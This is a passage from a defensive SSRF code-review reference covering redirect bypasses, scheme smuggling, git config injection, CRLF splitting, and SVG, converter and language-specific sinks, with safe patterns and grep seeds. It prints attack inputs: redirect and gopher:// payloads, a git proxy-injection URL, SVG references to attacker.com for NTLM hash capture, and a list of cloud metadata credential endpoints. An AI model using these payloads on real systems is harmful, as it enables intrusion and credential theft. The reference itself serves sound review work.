`httpAgent`/`httpsAgent` (or a single `agent`) **with redirect-following enabled**, or per-URL validation that isn't repeated after the client follows a scheme change. Fix: attach the guarding agent to **both** protocols (and disable cross-scheme redirects), or re-validate the resolved host on **every** redirect hop.

### Redirect status / response-shape bypass matrix

| Trick | Example (initial → redirect) | Why the filter misses it |
|-------|------------------------------|--------------------------|
| Full 3xx family | `200`-only/301-302-only mock vs `303`/`305`/`307`/`308` Location | Validator/test reasons about 301/302 only |
| Non-standard 3xx | `HTTP/1.1 332` + `Location: http://169.254.169.254/` | libcurl/permissive clients still follow |
| Method/body preserving | `308 Location: http://169.254.169.254/...` on a POST | 307/308 replay verb+body to internal target |
| Scheme switch | `302 Location: gopher://127.0.0.1:6379/_…` | Scheme allowlist checked on first URL only |
| Internal/alt-encoded host | `302 Location: http://0xa9fea9fe/` | Host/IP check never re-runs on `Location` |
| Fake extension | `GET /thumb.jpg` → `301` → metadata | URL-extension allowlist passes on first hop |
| Content-type/body spoof | `301` carrying `Content-Type: image/jpeg` + fake body → metadata | Response-shape check trusts the redirect, not final host |
| `Location` on 201/200 | `201`/`200` + `Location`/`Content-Location` | Validator only inspects 3xx |
| Non-HTTP redirect | `RTSP/1.0 301 Location: http://169.254.169.254/` | Redirect-follow not limited to HTTP |

### SAST signal and safe pattern

**VULN condition**: a user-controlled outbound fetch where the client **auto-follows redirects** and the destination is validated **only before the first request** (no per-hop re-check). Default-follow clients are the norm — flag them explicitly.

**SAFE**: either disable auto-follow and handle redirects manually, **or** re-validate **every hop** — re-parse `Location` → IDNA/normalize host → re-resolve DNS → block private/link-local/metadata ranges → **re-check the scheme allowlist** → pin the resolved IP for the connect — and cap with a small **max-redirect** limit.

```java
// VULNERABLE: defaults follow redirects to internal targets
URL url = new URL(userInput);
HttpURLConnection conn = (HttpURLConnection) url.openConnection();
conn.setFollowRedirects(true);          // default — follows 3xx (incl. 307/308) to internal
restTemplate.getForObject(userInput, String.class);   // RestTemplate follows by default

// SAFE: disable auto-follow; validate each hop manually before reconnecting
conn.setInstanceFollowRedirects(false);
```

```python
# VULN: requests follows redirects by default; only the first URL was checked
requests.get(user_url)                              # allow_redirects=True by default

# SAFE: no auto-follow; re-validate Location host+scheme+resolved-IP each hop, cap hops
resp = requests.get(user_url, allow_redirects=False)
# loop: parse resp.headers["Location"] -> allowlist host -> scheme in {http,https}
#       -> resolve -> reject private/metadata -> pin IP -> refetch (max N hops)
```

```javascript
// VULN: axios/fetch follow redirects by default
await axios.get(userUrl);
await fetch(userUrl);                               // redirect: 'follow' (default)

// SAFE: take manual control and re-validate each Location
await axios.get(userUrl, { maxRedirects: 0 });
await fetch(userUrl, { redirect: 'manual' });
```

```go
// SAFE: reject/re-validate redirects via CheckRedirect (default follows up to 10)
client := &http.Client{CheckRedirect: func(req *http.Request, via []*http.Request) error {
    return http.ErrUseLastResponse // or validate req.URL host/scheme/resolved-IP, cap len(via)
}}
```

```php
// VULN: libcurl follows Location and (if enabled) cross-scheme redirects
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);

// SAFE: don't auto-follow; if you must, constrain protocols on BOTH initial and redirect
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, false);
curl_setopt($ch, CURLOPT_PROTOCOLS,       CURLPROTO_HTTP | CURLPROTO_HTTPS);
curl_setopt($ch, CURLOPT_REDIR_PROTOCOLS, CURLPROTO_HTTP | CURLPROTO_HTTPS); // blocks redirect->file/gopher
curl_setopt($ch, CURLOPT_MAXREDIRS,       3);
```

**Grep seeds** — redirect-following clients on a user-controlled fetch, and validators that check before the fetch but never re-check `Location`:
```bash
# default-follow or explicit-follow on outbound clients
rg -n "allow_redirects\s*=\s*True|setFollowRedirects\(true\)|setInstanceFollowRedirects\(true\)|CURLOPT_FOLLOWLOCATION|maxRedirects|redirect:\s*'follow'|FollowRedirects" --glob '*.{py,js,ts,java,go,php,rb,cs}'
# follow enabled WITHOUT a redirect-protocol restriction (cross-scheme redirect risk)
rg -n "CURLOPT_FOLLOWLOCATION" --glob '*.php' | rg -v "CURLOPT_REDIR_PROTOCOLS"
# host/allowlist validated once, then a separate fetch (no per-hop re-validation)
rg -n "allowlist|allowed.?hosts|urlparse|new URL\(|url\.Parse" -A6 --glob '*.{py,js,ts,java,go}' | rg -n "requests\.|fetch\(|axios|http\.Get|HttpClient|openConnection"
```
**SAFE**: `allow_redirects=False` / `redirect:'manual'` / `maxRedirects:0` / `CheckRedirect`, or re-run the full host+scheme+resolved-IP allowlist on each `Location` with a max-hop cap.

## Scheme Allowlist / Protocol Smuggling

When the client is **not** restricted to `{http, https}`, an attacker swaps the scheme to reach non-HTTP services and escalate beyond a read-only fetch. `java.net.URL.openConnection()` handles `file`, `jar`, `ftp`, `netdoc`; `libcurl` (PHP `curl`, shell-outs) additionally handles `gopher`, `dict`, `ldap`, `tftp`, `smtp`, `imap`, `telnet`; PHP stream wrappers add `php://`, `data://`, `expect://`. In Python the fetching library decides: `urllib`/`urllib.request.urlopen` handles `file://` (reading a local file → SSRF→LFI) and `ftp://`, whereas `requests` does **not** (it raises `InvalidSchema`) — so a `file://` payload reaches a local-file read through a `urllib`-based sink but not a `requests`-based one.

```java
// VULNERABLE: URL client that supports non-HTTP schemes
// Java URL.openConnection() supports: file://, jar://, ftp://, netdoc://
// If curl is used server-side (via exec), gopher://, dict://, ldap:// may be available
URL url = new URL(userInput);
InputStream is = url.openStream();  // file:// reads local files — also SSRF→LFI
```

**Escalation map (why scheme restriction matters):**

| Scheme | Reachable service | Impact |
|--------|-------------------|--------|
| `gopher://` | Redis, Memcached, FastCGI/PHP-FPM, MySQL, PostgreSQL, SMTP | Arbitrary multiline protocol writes → **RCE** (cron/authorized_keys/webshell, FastCGI `PHP_VALUE`), cache poisoning, mail relay |
| `dict://` | Redis, Memcached, FTP, any line-oriented service | Single-command probe/write, service fingerprint |
| `file://` / `netdoc://` | Local filesystem **or** (Windows) remote UNC share when authority is a hostname | Local file disclosure (SSRF→LFI); **also** outbound SMB → NTLMv2 hash leak / relay when `file://attacker/share/...` or `\\attacker\share\...` is followed (ImageMagick/SVG, DB `xp_dirtree`, etc.) — do **not** collapse hostname-form `file://` to "LFI only" |
| `ftp://` | FTP + (Java/Python FTP injection) | Firewall pinhole / outbound connection smuggling |
| `php://`, `data://`, `expect://` | PHP wrapper engine | LFI/RCE when `file_get_contents`/`fopen` take the URL |

`gopher://` is the highest-value escalation because it lets the attacker write **arbitrary bytes with CRLF** to a backend TCP port — Redis `CONFIG SET dir`/`save`, Memcached `set`, and FastCGI records all become RCE primitives. Cross-ref `rce.md`, `path_traversal_lfi_rfi.md`, `php_security.md`.

**SAST takeaway**: require an explicit scheme allowlist (`scheme in {"http","https"}`) **before** the outbound call; flag any client where the scheme is derived from user input or defaulted by the URL parser. Restricting scheme alone is not a full SSRF fix (host still needs allowlisting) but its absence turns SSRF into RCE.

## VCS Clone Config-Injection SSRF (`git http.proxy` and friends)

When an app clones/fetches a user-supplied repository URL (project import, "connect a repo", CI source), the raw URL can smuggle git **config keys** that redirect git's own HTTP through an attacker-chosen proxy — full SSRF into the internal network — even when the app validated the host of the URL.

```go
// VULN: raw user URL becomes part of a -c http.<url>.* config key
flags = append(flags, "-c", fmt.Sprintf("http.%s.extraHeader=%s", userURL, authHeader))
// userURL = "http://user@allowed.example/.proxy=http://169.254.169.254:80"
// → effective config: http.proxy = http://169.254.169.254:80  (git routes through it)
```

**VULN condition**: user URL/import string flows into a `git -c key=value`/`--config` builder where the key is derived from the URL, or into `git clone|fetch|ls-remote` argv where it can begin with `-`. **SAFE**: never build a `git config` key from a user URL; pin `-c http.followRedirects=false`, set `protocol.ext.allow=never` and `GIT_PROTOCOL_FROM_USER=0`; allowlist scheme+resolved host *and* reject values starting with `-`. This is the SSRF face of the VCS argument/config-injection sink — its RCE face (`core.fsmonitor`/`core.sshCommand`/`ext::`) is in `rce.md`.

## CRLF / Request Splitting in Outbound URL

A newline (`\r\n`, `%0d%0a`, or raw `\n`) in a user-controlled URL component (host, port, path, or a header value built from the URL) lets the attacker inject additional request headers or smuggle a **second** request to the backend. This is the mechanism behind `gopher://` payloads and also bites plain HTTP clients that do not reject control characters in the URL.

```python
# VULN: user value with CRLF reaches the request line / headers
host = request.args["host"]            # "169.254.169.254:80/%0d%0aX-Injected: 1"
requests.get(f"http://{host}/api")     # splits into attacker-controlled headers

# VULN: port/path concatenation enables protocol injection via gopher/redis
url = f"gopher://127.0.0.1:6379/_{payload}"  # payload contains %0d%0a Redis commands
```

**VULN condition**: user input flows into a URL/host/port/path that is passed to an outbound client without rejecting/encoding `\r`, `\n`, `%0d`, `%0a`, `%0d%0a` (and double-encoded `%250d%250a`). Also flag header values built from user-controlled URL parts.

**Unicode-to-latin1 truncation (Node.js <= 8)**: a control-character filter that only rejects literal `\r`/`\n` is bypassable when high-codepoint Unicode characters in the request path truncate to CR/LF bytes as the client serializes the request to the wire (latin1). E.g. `U+010D`/`U+010A` (`č`/`Ċ`) collapse to `0x0D`/`0x0A`, smuggling CRLF and splitting the outbound request. Flag user-controlled Unicode reaching the path of a zero-length-body request (GET/DELETE) on legacy Node; SAFE = build the URL from properly-encoded components and reject non-ASCII in the request target.

**Grep seeds**: `\\r|\\n|%0d|%0a|%0D%0A` adjacent to `requests\.|http\.|fetch\(|curl|urlopen|HttpClient`; f-strings/concatenation building `host:port` or header values from request input.

**SAFE**: reject any URL containing control characters before the request; build outbound requests with a single URL object (never string-concatenate authority); use clients that refuse CR/LF in the request target. Cross-ref `http_response_splitting.md`, `smuggling_desync.md`, `crlf` handling in `correlation_header_injection.md`.

## SVG Rasterization as SSRF Sink

When the server **processes** a user-supplied SVG (thumbnail, preview, PDF export, format conversion via `librsvg`/ImageMagick/Inkscape/headless browser/`resvg`), external references inside the SVG fire as **server-side** outbound requests (and local file reads). The upload looks like an image; the rasterizer is the SSRF sink.

```xml
<!-- VULN: each of these fetches server-side when the SVG is rendered -->
<image xlink:href="http://169.254.169.254/latest/meta-data/" .../>      <!-- raster image ref -->
<?xml-stylesheet type="text/css" href="http://169.254.169.254/"?>       <!-- stylesheet ref -->
<pattern><image xlink:href="http://127.0.0.1:6379/"/></pattern>        <!-- pattern fill ref -->
<style>@font-face{font-family:x;src:url('http://169.254.169.254/')}</style>  <!-- font ref -->
<!-- UNC / SMB (Windows ImageMagick): hostname after file:// — NOT local LFI -->
<image xlink:href="file://attacker.com/share/poc.svg"/>                 <!-- outbound SMB → NTLMv2 hash leak / relay -->
```

**VULN condition**: user-uploaded/POSTed SVG (or any XML the renderer treats as SVG) is rendered server-side without disabling external resource loading. SVG is also XML — the same input can carry XXE (cross-ref `xxe.md`) and, if served inline to a browser, stored XSS (cross-ref `xss.md`).

### UNC-style `file://hostname/share` → NTLM (Windows ImageMagick)

Distinct from `http(s)://` metadata SSRF and from local `file:///etc/passwd` / `file:///C:/Windows/win.ini` LFI.

- **VULN**: SVG (or MVG/MSL) external ref uses **hostname-form** `file://` — `file://attacker.com/share/x`, `file:////attacker.com/share/x`, or `\\attacker.com\share\x` — and ImageMagick/`convert`/`MagickWand`/`Imagick` follows it on a **Windows** worker. The OS initiates outbound SMB and authenticates with the process identity → attacker captures **NTLMv2** (offline crack or SMB relay). Confirm when: upload/preview path runs ImageMagick (or another Windows file API that resolves UNC) on user SVG/bytes **and** `policy.xml` does **not** deny `URL`/`HTTP`/`HTTPS`/`MSL` **and** `path` patterns `url:*` / `file:*` (or equivalent network isolation). **Do not CLOSE** as "file:// is only LFI" or "SVG SSRF already covered by http examples" — the scheme table's LFI row does **not** discharge UNC outbound.
- **SAFE**: ImageMagick `policy.xml` denying coder `URL`/`HTTP`/`HTTPS`/`MSL`/`FILE` and path `url:*`/`file:*` (with `MAGICK_CONFIGURE_PATH` actually loaded); strip all `href`/`xlink:href`/`url()` before rasterize; run convert in a sandbox with **no outbound SMB/445** (and no domain creds); reject SVG or re-encode via a library that never resolves remote/UNC refs (e.g. forced raster with remote fetch off). Cross-ref MSSQL `xp_dirtree` UNC NTLM in the DB-sinks table — same impact, different sink.

**Grep seeds**: `rsvg|imagemagick|convert .*\.svg|inkscape|resvg|puppeteer|playwright|wkhtmlto|cairosvg|svg2(png|pdf)|MagickWand|Imagick|MiniMagick`; upload handlers accepting `image/svg+xml`; also `file://` / `\\\\` inside SVG/XML fixtures reaching those sinks.

**SAFE**: disable external entity/resource loading in the renderer (e.g. ImageMagick policy.xml denying `URL`/`HTTPS`/`HTTP`/`MSL`/`FILE`/`text` and path `url:*`/`file:*`; `cairosvg`/`resvg` with remote fetch off); sanitize SVG (strip `href`/`xlink:href`/`xml-stylesheet`/`@font-face`/external `url()`); rasterize in a network-isolated sandbox (block SMB/445 too). Cross-ref `arbitrary_file_upload.md`.

## Media / Document Converter SSRF

Converters that parse a user-supplied media or document file follow embedded URLs/playlists/segment lists server-side — SSRF plus local file disclosure, no URL parameter required.

- **ffmpeg / video converters**: HLS `.m3u8` playlists and crafted `.avi`/container files reference external or `file:`/`concat:`/`http:` segments — ffmpeg fetches them and can splice local files into the output (`file_reading` AVI trick).
- **ImageMagick**: MVG/MSL and SVG delegates with `url(...)`, `image:`/`https:` directives reach remote and local resources (cross-ref `rce.md` for delegate command injection). On Windows, UNC-style `file://host/share` / `\\host\share` in those refs also triggers outbound SMB → NTLMv2 leak (see SVG UNC subsection above).
- **PDF / office / HTML-to-X renderers**: remote images, stylesheets, XInclude, or `<iframe>`/`<img>` in the source document are fetched during conversion.

**VULN condition**: user controls the file (or a URL inside it) handed to a converter that resolves embedded references, with no scheme/host restriction on those references.

**Grep seeds**: `ffmpeg|m3u8|concat:|libavformat`; `convert |mogrify|MagickWand|Image::Magick`; `wkhtmltopdf|weasyprint|xhtml2pdf|pdfkit|libreoffice|unoconv|gotenberg|prince`.

**SAFE**: convert with remote/non-essential protocols disabled (ffmpeg `-protocol_whitelist file,crypto` scoped tightly; ImageMagick policy.xml; PDF renderer with remote fetch disabled); run converters in a sandbox with no egress and no sensitive filesystem access.

## Java Additional SSRF Sinks

```java
// VULNERABLE: XML parser as SSRF vector
DocumentBuilder db = DocumentBuilderFactory.newInstance().newDocumentBuilder();
db.parse(new InputSource(userInput));   // userInput = "http://169.254.169.254/"

// VULNERABLE: ImageIO fetching remote URL
BufferedImage img = ImageIO.read(new URL(userInput));

// VULNERABLE: URL class loader loading from user URL
URLClassLoader loader = new URLClassLoader(new URL[]{new URL(userInput)});

// VULNERABLE: Jsoup connecting to user URL
Document doc = Jsoup.connect(userInput).get();

// VULNERABLE: Apache HttpComponents
CloseableHttpClient client = HttpClients.createDefault();
HttpGet get = new HttpGet(userInput);
client.execute(get);

// VULNERABLE: XSLT processor fetches remote resources server-side (SSRF + local file read + port scan)
Transformer t = TransformerFactory.newInstance()
    .newTransformer(new StreamSource(userInput));   // stylesheet URL, or a stylesheet with
                                                    // document('http://169.254.169.254/'),
                                                    // <xsl:import href="http://…"/> / <xsl:include>
t.transform(new StreamSource(userXml), new StreamResult(out));

// VULNERABLE: XML parsers that fetch a URL as the "source" (also XXE — cross-ref xxe.md)
new org.dom4j.io.SAXReader().read(userInput);        // dom4j reads a remote URL
JAXBContext.newInstance(Foo.class).createUnmarshaller()
    .unmarshal(new java.net.URL(userInput));         // JAXB unmarshal from URL
SAXParserFactory.newInstance().newSAXParser().parse(userInput, handler);  // SAXParser URL overload

// VULNERABLE: other popular JVM HTTP clients taking a full user URL
asyncHttpClient().prepareGet(userInput).execute();   // AsyncHttpClient (org.asynchttpclient)
requestFactory.buildGetRequest(new com.google.api.client.http.GenericUrl(userInput)).execute();  // google-http-client

// VULNERABLE: utility "download/read from URL" helpers that fetch behind an innocuous API
FileUtils.copyURLToFile(new java.net.URL(userInput), dest);   // Apache Commons IO — copies URL bytes to a file
IOUtils.toByteArray(new java.net.URL(userInput));             // Commons IO — reads a URL into memory
new Tika().parse(TikaInputStream.get(new java.net.URL(userInput)));  // Apache Tika fetches the URL to detect/parse
```
*(These JVM sinks apply equally to **Kotlin** — same libraries, same footgun.)*

**SAFE (XML/XSLT)**: disable external access on the factory — `tf.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "")` and `ACCESS_EXTERNAL_STYLESHEET`/`ACCESS_EXTERNAL_SCHEMA` set to `""` — or register a `URIResolver`/`EntityResolver` that blocks network + `file:` access; parse **bytes you fetched through an SSRF-guarded client**, never a URL. **SAFE (HTTP clients)**: validate the URL host against an allowlist and re-check the post-DNS IP against private/link-local/loopback ranges before the request.

## Python Additional SSRF Sinks

Beyond the HTTP clients in the grep-seed table, several popular Python libraries **fetch a URL as a side effect of "parsing"** — the request is hidden behind a parser/loader API, so it is easy to miss in review.

```python
# VULNERABLE: feed reader fetches the URL server-side (RSS/Atom import, "subscribe to feed")
import feedparser
feed = feedparser.parse(user_url)          # feedparser.parse() accepts a URL and fetches it

# VULNERABLE: pyquery loads a document straight from a URL
from pyquery import PyQuery as pq
doc = pq(url=user_url)                      # pq(url=...) fetches via lxml/urllib

# VULNERABLE: lxml parses a remote URL (also an XXE sink — cross-ref xxe.md)
from lxml import html, etree
tree = html.parse(user_url)                # lxml.html.parse(url) / etree.parse(url) fetch remote
# VULNERABLE: requests-html renders + fetches (HTMLSession pulls the page, then JS subresources)
from requests_html import HTMLSession
r = HTMLSession().get(user_url)
# VULNERABLE: pandas readers accept a URL and fetch it via urllib (data-import / "load from URL" features)
import pandas as pd
df = pd.read_csv(user_url)                 # also read_html(url)/read_json(url)/read_excel(url)/read_parquet(url)

# SAFE: resolve the URL, block private/link-local/loopback + non-http(s) schemes,
# then fetch bytes yourself and hand only the bytes to the parser:
resp = safe_fetch(user_url)                # allowlist scheme+host, re-check post-DNS IP
feed = feedparser.parse(resp.content)      # parse bytes, never let the parser do the request
doc  = pq(resp.text)                        # pass a string, not url=
tree = html.fromstring(resp.content)        # fromstring/XML(bytes), not parse(url)
```

**Where to look**: "import from RSS/URL", link-preview/oEmbed, scraping, and HTML-to-PDF features that pass a user-controlled value into `feedparser.parse`, `pq(url=…)`, `lxml.(html|etree).parse`, `requests_html`, or a document renderer (`weasyprint`, `xhtml2pdf`, `pdfkit`/wkhtmltopdf) — each performs the outbound request internally. The fix is always: fetch the bytes through an SSRF-guarded client, then parse the **bytes/string**, never the URL.

## PHP Additional SSRF Sinks

**WordPress HTTP API — the `wp_safe_*` split is the whole game.** WordPress powers a large share of PHP sites, so its HTTP helpers are a top SSRF surface:

```php
// VULNERABLE: the plain variants fetch ANY user URL with no SSRF check
$r = wp_remote_get($user_url);        // also wp_remote_post / wp_remote_request / wp_remote_head
// "SAFE"-ish: the wp_safe_* variants set reject_unsafe_urls=true → wp_http_validate_url()
$r = wp_safe_remote_get($user_url);   // wp_safe_remote_post / _request / _head
```
**Do not treat `wp_safe_remote_*` as fully safe.** `wp_http_validate_url()` only permits `http`/`https` and ports **80/443/8080**, and it blocks `127.0.0.1` — but it does **not** block `169.254.169.254` (cloud metadata), and it validates the host then lets the stack re-resolve at fetch time, so it is **defeatable by DNS rebinding** and by metadata IPs. Flag `wp_remote_*` on a user URL as SSRF, and flag `wp_safe_remote_*` where the target could be a metadata endpoint or attacker-controlled DNS. **SAFE**: pin/allowlist the host, block link-local/metadata ranges explicitly, and re-check the resolved IP at connect time (defeat rebinding).

**Stream-wrapper & parser fetch sinks — "any filename is a URL when `allow_url_fopen=On`".** PHP resolves `http(s)://`, `ftp://`, `php://`, `data://`, `phar://` (and `gopher://` via curl) through stream wrappers, so a large family of filename-accepting functions fetch a remote URL server-side — the request is hidden behind a "load/read/parse image" API:

```php
getimagesize($user_url);                 // fetches remote image to read dimensions
exif_read_data($user_url);               // fetches, parses EXIF
imagecreatefromjpeg($user_url);          // GD: also *png/*gif/*webp from URL
simplexml_load_file($user_url);          // XML parser fetch (also XXE — cross-ref xxe.md)
(new DOMDocument)->load($user_url);       // and ->loadHTMLFile($user_url)
XMLReader::open($user_url);
new SoapClient($user_wsdl_url);          // WSDL fetched at construction (cross-ref SOAP row above)
new Imagick($user_url);                  // ImageMagick from URL; also ->readImage($user_url)
readfile($user_url); file($user_url); copy($user_url, $dst); get_headers($user_url);
fsockopen($user_host, $user_port);       // raw socket → SSRF + internal port scan
stream_socket_client("tcp://$user_host:$user_port");
```
**VULN condition**: any of these receives a user-influenced value while `allow_url_fopen` is on (default) or the function is curl/socket-backed. **SAFE**: set `allow_url_fopen=Off` where feasible; for functions that must take remote input, fetch bytes through an SSRF-guarded HTTP client (allowlist host, block private/link-local/metadata ranges, re-check post-DNS IP) and hand the parser a **local path or string**, never a URL; disable XML external entity loading for `simplexml_load_file`/`DOMDocument` (cross-ref `xxe.md`), and beware `phar://` (cross-ref `insecure_deserialization.md`).

## Ruby / Rails Additional SSRF Sinks

**"Upload/download from a remote URL" is the canonical Rails SSRF.** Attachment gems fetch a user-supplied URL server-side, so a mass-assignable `remote_*_url` attribute is a direct SSRF sink:

```ruby
# VULNERABLE: CarrierWave downloads the URL server-side (mass-assignable remote_<field>_url=)
@user.update(remote_avatar_url: params[:avatar_url])   # remote_<mounted>_url= → HTTP GET
# VULNERABLE: Shrine remote_url plugin (Down-backed) and Down itself
photo.image = { "url" => params[:url] }                # Shrine :remote_url plugin
Down.download(params[:url])                             # Down (also backs Shrine/ActiveStorage helpers)
```
CarrierWave added SSRF protection via the `ssrf_filter` gem — flag any `skip_ssrf_protection`/disabled filter, and any upgrade-lagging version with no filter at all. **SAFE**: keep `ssrf_filter` on; allowlist the host; block private/link-local/metadata ranges and re-resolve at connect time (DNS rebinding).

**`Kernel#open` / `open-uri` — SSRF *and* RCE.** `open(user)` and `URI.open(user)` accept `http(s)://` (SSRF, and open-uri follows `http→ftp` redirects), a plain path (arbitrary file read), **and** a `"|command"` string (command execution). Prefer `URI.parse(user).open` (no pipe/command form) over bare `Kernel#open`, and reject non-`http(s)` schemes.

```ruby
# VULNERABLE: image/scrape/preview helpers that fetch a user URL (many go through Kernel#open)
MiniMagick::Image.open(params[:url])   # opens remote URL via Kernel#open → SSRF + RCE (|cmd) — cross-ref rce.md
MetaInspector.new(params[:url])        # link-preview/scraper: fetches the URL
agent = Mechanize.new; agent.get(params[:url])   # scraping agent follows the URL + redirects
```
**Where to look**: `remote_*_url=` assignment (CarrierWave/Shrine), `Down.download`, `MiniMagick::Image.open`, `MetaInspector.new`, `Mechanize#get`, and any `open(...)`/`URI.open(...)` on a request value — plus link-preview/oEmbed gems (`opengraph`, `oembed`). **SAFE**: validate/allowlist the host, block metadata + private ranges with re-resolution, pass parsers a local path/`StringIO`, and never hand a raw request value to `Kernel#open`.

## Go Additional SSRF Sinks

Beyond the base-override HTTP clients (resty / req / sling in the table above), popular Go scraping, feed, and download libraries fetch a user URL server-side:

```go
// VULNERABLE: scrapers that fetch the URL for you
doc, _ := goquery.NewDocument(userURL)        // deprecated helper: fetches userURL then parses
c := colly.NewCollector(); c.Visit(userURL)   // colly crawls the URL (and its links) server-side

// VULNERABLE: feed parser fetches the feed URL (parallel to Python feedparser)
feed, _ := gofeed.NewParser().ParseURL(userURL)

// VULNERABLE: multi-protocol downloader — SSRF + path traversal + protocol abuse
getter.Get(dstDir, userSrc)                   // hashicorp/go-getter: http/https, git::, s3::, file:// …

// VULNERABLE: reverse proxy whose upstream is user-derived → SSRF (the server forwards to attacker host)
target, _ := url.Parse(userTarget)
httputil.NewSingleHostReverseProxy(target).ServeHTTP(w, r)   // also a custom Director that sets req.URL from input
```
`hashicorp/go-getter` is used by infra tooling (Terraform/Packer/Nomad) and its own docs warn that fetching user-supplied URLs enables SSRF, path traversal, and DoS — the `file://`/`git::`/`s3::` schemes add local-file read and protocol abuse on top of plain SSRF. **SAFE**: for scrapers/feeds, fetch bytes through an SSRF-guarded `http.Client` (allowlist host, block private/link-local/metadata ranges, re-check the resolved IP, and set a `CheckRedirect` that re-validates every hop) and hand the parser a reader — e.g. `goquery.NewDocumentFromReader(resp.Body)`; for `go-getter`, restrict the allowed protocols/getters and disallow `file://` on untrusted input.

> **Go safety note**: Go's `encoding/xml` does **not** resolve external entities/DTDs, so it is not an XXE→SSRF sink the way Java/PHP XML parsers are — don't flag it as one.

## Non-HTTP Outbound Clients and the Mesh Sidecar

SSRF is not only an HTTP-client problem. A user-controlled **gRPC target string** or a user-controlled **`ws://`/`wss://`** URL is an outbound-request sink that a URL/host allowlist built for `http.Client` usually never inspects, and on a service mesh every outbound request leaves with the workload's own identity.

### gRPC channel target

A gRPC channel takes a **target string**; if it is user-controlled the channel dials wherever the string points, including internal services and unix sockets. Go `grpc.NewClient` resolves the target with the `dns` scheme by default (the deprecated `grpc.Dial` uses `passthrough`); Python `grpc.insecure_channel(target)` and `grpc.secure_channel(target, creds)` take the target directly; Java `ManagedChannelBuilder.forTarget` and grpc-js `new Client` take a target the same way. The gRPC name-resolution spec accepts the schemes `unix:`, `unix-abstract:`, `vsock:`, `ipv4:`, and `ipv6:`, so a target string can reach a unix-domain socket or an explicit internal IP that an `http://`-oriented blocklist never sees.

**Grep seeds**:
```bash
rg -n "grpc\.NewClient|grpc\.Dial|insecure_channel|secure_channel|ManagedChannelBuilder\.forTarget|new Client\(" --glob '*.{go,py,java,js,ts}'
```

**SAFE**: build the channel from a fixed, config-supplied target (or an allowlist of service names); never pass a request value as the target; if cross-service targets must be dynamic, validate against an allowlist of `host:port` and reject `unix:` / `unix-abstract:` / `vsock:` schemes.

### WebSocket client

A server-side WebSocket client (Node `ws`, Python `websockets`, Go gorilla `Dialer.Dial`) that opens a user-controlled `ws://`/`wss://` URL connects outbound to internal hosts. The WebSocket opening handshake is an **HTTP `GET` with `Upgrade: websocket`** that carries the request **path and query** (RFC 6455), so even a plain-HTTP internal endpoint that never speaks WebSocket still receives the attacker's `GET` — a read or trigger of internal HTTP routes reached through a WS sink.

**SAFE**: allowlist the WebSocket host and scheme and resolve-and-pin the IP before connecting, exactly as for an HTTP SSRF guard; do not derive the WS URL from request input.

### Service-mesh sidecar (Istio / Envoy)

Inside a mesh, an app's outbound traffic exits through its **sidecar carrying the workload's own mTLS identity**, and `AuthorizationPolicy` matches on `source.principal`. So mesh **identity / authorization policies stop nothing** against an SSRF that originates inside the workload — the forged request legitimately carries the workload's identity, and any peer that trusts that principal accepts it. What still constrains the blast radius is **egress restriction** (Istio `REGISTRY_ONLY` outbound mode, egress gateways, Kubernetes `NetworkPolicy`), weighed the same way this file already weighs egress controls. The Envoy **admin interface on `:15000`** is pod-internal and a prime localhost SSRF target: `GET /config_dump` (Envoy attempts to redact private keys and passwords) and `GET /clusters` read mesh config and the upstream list, while its mutating endpoints require `POST`.

**Grep seeds**:
```bash
rg -n "AuthorizationPolicy|source\.principal|REGISTRY_ONLY|egressGateway|:15000|config_dump|/clusters" --glob '*.{yaml,yml}'
```

## SSRF in Cloud/Kubernetes Environments — Additional Targets

When running on cloud/k8s, these internal URLs are high-value SSRF targets:
- `http://169.254.169.254/` — AWS/Azure/GCP instance metadata (the shared link-local IP)
- `http://instance-data/latest/meta-data/` — AWS hostname alias for the metadata IP (bypasses IP-string blocklists)
- `http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}` — AWS ECS/Fargate task-role credentials; the path is the per-task value of the `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` env var (**not** a fixed `/v2/credentials/` path), so an SSRF must know or leak that value to hit it
- `${AWS_CONTAINER_CREDENTIALS_FULL_URI}` plus an `Authorization` token read from a file — AWS **EKS Pod Identity** credentials; both the full URL and the token come from the pod's env/filesystem, not a fixed link-local IP
- AWS **Lambda** — the execution-role keys are exposed as **environment variables** (`AWS_ACCESS_KEY_ID` / `AWS_SECRET_ACCESS_KEY` / `AWS_SESSION_TOKEN`), so an env-var-read gadget is the usual credential path there; the Lambda **runtime API** `GET http://${AWS_LAMBDA_RUNTIME_API}/2018-06-01/runtime/invocation/next` returns the next invocation's event (documented behavior)
- `http://metadata.google.internal/computeMetadata/v1/...?recursive=true` — GCP; requires header `Metadata-Flavor: Google` **and rejects any request carrying `X-Forwarded-For`** (recursive pulls whole subtrees)
- `http://169.254.169.254/metadata/instance` — Azure IMDS; requires header `Metadata: true` and the request must **not** carry `X-Forwarded-For`
- `${IDENTITY_ENDPOINT}` with header `X-IDENTITY-HEADER: ${IDENTITY_HEADER}` — Azure **App Service / Functions** managed-identity token endpoint; the header value is the rotated `IDENTITY_HEADER` env var, so the endpoint is not reachable by URL alone
- `http://100.100.100.200/latest/meta-data/` — Alibaba Cloud metadata
- `http://169.254.169.254/metadata/v1.json` — DigitalOcean (no header)
- `http://169.254.169.254/opc/v1/instance/` and `http://192.0.0.192/latest/meta-data/` — Oracle Cloud (two distinct endpoints/IPs)
- `http://metadata.tencentyun.com/latest/meta-data/` — Tencent Cloud
- `http://169.254.169.254/openstack/latest/meta_data.json` — OpenStack / Huawei Cloud
- `https://metadata.packet.net/userdata` — Equinix Metal / Packet
- `http://kubernetes.default.svc/` — K8s API server (internal)
- `http://10.0.0.1/` — typical internal gateway
- Redis on `redis://localhost:6379` — via gopher:// if supported

Flag any user-controlled URL fetch where these are not explicitly blocked. Note that hostname aliases (`instance-data`, `metadata.google.internal`, `metadata.tencentyun.com`) and the alternate IPs (`169.254.170.2`, `100.100.100.200`, `192.0.0.192`) defeat blocklists that only string-match `169.254.169.254`.

